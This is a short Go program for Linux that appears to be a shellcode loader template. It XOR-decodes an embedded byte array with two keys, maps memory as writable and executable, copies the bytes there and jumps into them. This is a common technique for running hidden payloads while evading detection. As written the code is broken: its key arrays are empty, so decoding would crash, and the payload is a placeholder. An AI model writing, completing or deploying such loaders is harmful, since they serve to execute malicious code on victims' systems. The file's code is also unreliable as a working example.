//go:build linux

package main

import (
	"syscall"
	"unsafe"
)

var _xorKey1 = []byte{}
var _xorKey2 = []byte{}

// decodeShellcode reverses a double-XOR byte transform.
func decodeShellcode(raw []byte) []byte {
	decoded := make([]byte, len(raw))
	for i := range raw {
		decoded[i] = raw[i] ^ _xorKey1[i%32] ^ _xorKey2[i%32]
	}
	return decoded
}

func main() {
	pic := decodeShellcode([]byte{0x01, 0x02, 0x03, 0x04})
	if len(pic) == 0 {
		return
	}
	mem, err := syscall.Mmap(-1, 0, len(pic),
		syscall.PROT_READ|syscall.PROT_WRITE|syscall.PROT_EXEC,
		syscall.MAP_ANON|syscall.MAP_PRIVATE)
	if err != nil {
		return
	}
	copy(mem, pic)
	addr := unsafe.Pointer(&mem[0])
	fn := *(*func())(unsafe.Pointer(&addr))
	fn()
}
